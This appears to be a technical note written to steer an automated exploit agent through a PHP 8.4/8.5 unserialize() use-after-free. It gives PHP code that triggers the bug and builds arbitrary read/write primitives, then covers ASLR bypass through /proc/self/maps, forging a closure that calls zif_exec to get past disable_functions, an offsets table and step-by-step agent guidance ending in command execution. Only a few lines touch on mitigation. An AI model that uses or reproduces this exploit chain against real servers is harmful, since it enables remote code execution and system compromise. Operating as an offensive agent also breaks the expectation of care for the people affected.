# Notes: PHP UAF to Read/Write Primitives for Exploit Agent

## Overview
Target: Convert a PHP Use-After-Free (primarily the shared `unserialize()` context UAF in PHP 8.4/8.5) into reliable arbitrary read/write primitives, then escalate to `disable_functions` bypass + RCE.

Primary sources:
- PHP bug: https://github.com/php/php-src/issues/24481 (UAF in `var_destroy()` during re-entrant `unserialize()`)
- PoC / analysis: https://github.com/zerozenxlabs/PHP-8.5-8.4-disable_functions-escape
- Related (different vector): TimeAfterFree DateInterval UAF article

Affected: PHP 8.5.x / 8.4.x (confirmed 8.5.12, 8.4.27). Also reported on older versions in the official issue. Fixed in core (commit 08f4b64) by unregistering the unserialize context before `var_destroy()`.

## Vulnerability Summary

### Official Issue (#24481)
- **Type**: UAF in `var_destroy()` during `unserialize()` re-entrancy.
- **Trigger**: Nested `unserialize()` (from `__destruct`, `__wakeup`, `__unserialize`, or `Serializable::unserialize`) reuses the same `var_hash` / `BG(unserialize).data` after the outer context's `var_entries` chunks have been freed.
- `serialize_lock` is not held across the full nested call path, so the nested call sees dangling state.
- Additional write path: `var_push()` can write `zval*` into a freed node.
- Impact: Memory corruption, potential RCE. Silent data loss on unpatched builds can be used as a non-crash oracle.

### Practical Exploit Variant (zerozenxlabs)
- **Root cause refined**: Shared per-request back-reference table (`BG(unserialize).data`) stores raw `zval*` pointers into `HashTable::arData` buffers.
- Nested `unserialize()` creates a `stdClass` whose property table resizes (8 → 16 slots) → old `arData` is `efree()`'d.
- Shared context retains live pointers into the freed chunk.
- Userland reclaims the exact chunk with a controlled string (`$s0`).
- Subsequent `R:<id>;` back-references now operate on attacker-controlled memory → **read/write primitives**.

This is the strongest vector for an exploit agent. It yields pure userland-controlled R/W without needing to corrupt other objects first.

## Building the Read/Write Primitive

### Step 1: Trigger the UAF (property table resize)
```php
$inner = 'O:8:"stdClass":5:{s:2:"p0";s:2:"v0";s:2:"p1";s:2:"v1";s:2:"p2";s:2:"v2";s:2:"p3";s:2:"v3";s:2:"p4";s:2:"v4";}';
$outer = 'a:1:{i:0;C:1:"G":' . strlen($inner) . ':{' . $inner . '}}';

class G implements Serializable {
    public function serialize(): string { return ''; }
    public function unserialize(string $data): void {
        $obj = @unserialize($data, ['allowed_classes' => ['stdClass']]);
        // Force resize: 5 props → 8 slots → add more → 16 slots
        $obj->e5 = 'E5'; $obj->e6 = 'E6'; $obj->e7 = 'E7'; $obj->e8 = 'E8';
        // Reclaim the freed arData with a known string
        $s0 = str_repeat("\x00", 263);  // size chosen to match typical bin
        // ... continue with primitive confirmation
    }
}
@unserialize($outer, ['allowed_classes' => ['G', 'stdClass']]);
```

Key: The resize happens *inside* the nested `unserialize` while the outer context still holds pointers into the old buffer.

### Step 2: Confirm UAF + Controlled Write
Write a fake `zval` (IS_LONG with value 0xdeadbeef) at a known offset in `$s0` (typically +40, corresponding to a stored slot index) and read it back via `unserialize('R:4;')`.

```php
function wz(string &$s, int $off, int $val, int $ti): void {
    // Write 8-byte value + 4-byte type_info + padding
    for ($i = 0; $i < 8; $i++) $s[$off+$i] = chr(($val >> ($i*8)) & 0xff);
    for ($i = 0; $i < 4; $i++) $s[$off+8+$i] = chr(($ti >> ($i*8)) & 0xff);
    // ...
}
const TI_LONG = 0x00000004;
wz($s0, 40, 0xdeadbeef, TI_LONG);
$got = @unserialize('R:4;');
// Success: $got === 0xdeadbeef
```

### Step 3: Arbitrary Read Primitive
Craft a fake non-refcounted `zend_string` (IS_STRING) whose `val` pointer targets the desired address. Reading the length of the resulting string gives you 8 bytes from that address.

```php
const TI_STRING = 0x00000006;  // IS_STRING, non-refcounted
function arb_read64(int $addr, string &$s0): int {
    wz($s0, 40, $addr - 16, TI_STRING);  // -16 accounts for zend_string header
    $r = @unserialize('R:4;');
    return is_string($r) ? strlen($r) : 0;
}
```

**Why it works**: The dangling `zval*` in the shared context now points into `$s0`. By overwriting that zval to look like a string whose buffer starts at `target - 16`, `strlen()` on the unserialized result returns the 8 bytes at `target`.

### Step 4: Address Discovery (ASLR bypass)
- Parse `/proc/self/maps` for:
  - PHP binary base (`binary_base`)
  - Heap regions
- Scan heap for the 263-byte `zend_string` that is `$s0` to get `alloc_base`.
- Use `arb_read64` to walk objects and find a real closure (`zend_ce_closure` + `closure_handlers`).

### Step 5: Locate `zif_exec`
- Read `/proc/self/exe` (or `PHP_BINARY`) as ELF.
- Scan `.symtab` / data segments for the `zend_function_entry` of `"exec"` (num_args == 3).
- Compute runtime address: `binary_base + vma`.

### Step 6: Forge Callable Object (disable_functions bypass)
Overwrite the controlled memory (`$s0`) with:
1. Fake `zend_object` (refcount high, `GC_OBJECT`, real `.ce` and `.handlers` stolen from a legitimate closure).
2. Fake `zend_internal_function` whose `.handler` points at `zif_exec`.

Then:
```php
$fake = @unserialize('R:4;');
$fake($cmd);   // directly invokes zif_exec — never looks up "exec" by name
```

`disable_functions` is bypassed because the call never goes through the normal function name resolution / blacklist path.

## Key Structures & Offsets (x86_64, typical PHP 8.4/8.5)
These are from the PoC; verify on target build if needed.

| Item                        | Value / Offset          | Notes |
|-----------------------------|-------------------------|-------|
| `zend_string` header        | 24 bytes                | gc + h + len |
| `zend_object` size          | 56 bytes                | |
| `offsetof(zend_object, ce)` | 16                      | |
| `offsetof(zend_object, handlers)` | 24               | |
| `IS_LONG`                   | 0x00000004              | |
| `IS_STRING` (non-refcounted)| 0x00000006              | |
| `IS_OBJECT` + flags         | 0x00000308              | |
| `GC_OBJECT`                 | 0x00000018              | |
| `ZEND_ACC_CLOSURE`          | 0x400000                | |
| Fake zval write offset      | +40 in `$s0`            | Slot index used by `R:4;` |

## Reliability Notes
- 100% reliable in the published PoC (10/10 on both 8.5.12 and 8.4.27 in Docker).
- Works under ASLR, RELRO, NX, stack canaries (no GOT overwrite, no shellcode, no executable heap required).
- Heap layout is controlled by the exact size of the reclaim string and the timing of the resize.
- Multiple attempts (up to 20) are used in the PoC to handle minor layout variance.

## Alternative / Related Vector (TimeAfterFree)
The third source describes a separate DateInterval UAF ("TimeAfterFree"):
- Free DateInterval objects → reclaim with controlled data.
- Leak residual heap pointers / vtables.
- Build R/W by corrupting object pointers / function tables.
- Also claims `disable_functions` bypass + RCE across CLI / FPM / mod_php.

Less detailed than the unserialize PoC. Prefer the shared-context UAF for an agent because:
- The controlled reclaim + back-reference gives a clean R/W primitive without needing vtable corruption first.
- Full working PoC is public.

## Exploit Agent Guidance
1. **Confirm environment**: PHP version ≥ 8.4, `unserialize` available, `Serializable` or equivalent nesting possible.
2. **Trigger UAF** with the nested Serializable + property resize pattern.
3. **Establish R/W**:
   - Reclaim with known-size string.
   - Confirm with deadbeef long write/read.
   - Implement `arb_read64` via fake string.
4. **Info leak**:
   - `/proc/self/maps` + ELF parsing for bases.
   - Heap scan for `$s0` and real closure objects.
5. **Resolve `zif_exec`** (or other target like `zif_system`).
6. **Forge closure** and invoke with attacker-controlled argument.
7. **Post-exploitation**: Command execution, file write, etc. (PoC writes a file as root as confirmation).

### Detection / Mitigation Awareness
- Fixed by unregistering context before destroy (post-2026 patches).
- Temporary: isolate unserialize contexts (e.g. the uploadprogress_guard extension idea).
- Runtime mitigations (`disable_functions`, open_basedir) are bypassed by this technique.
- Hardened builds (RELRO etc.) do not stop this because execution stays in legitimate `.text`.

## References
- https://github.com/php/php-src/issues/24481
- https://github.com/zerozenxlabs/PHP-8.5-8.4-disable_functions-escape (uaf.php + README)
- Fix commit: 08f4b64e0ae69e51ca95b54717dc74405ba5f0f9
- Undercode article (DateInterval variant): https://undercodetesting.com/critical-php-8-sandbox-escape-exploit-timeafterfree-drops-bypass-disable_functions-and-achieve-rce-on-major-web-servers-video/

---
*Compiled for an exploit agent focused on turning the PHP UAF into usable read/write primitives.*
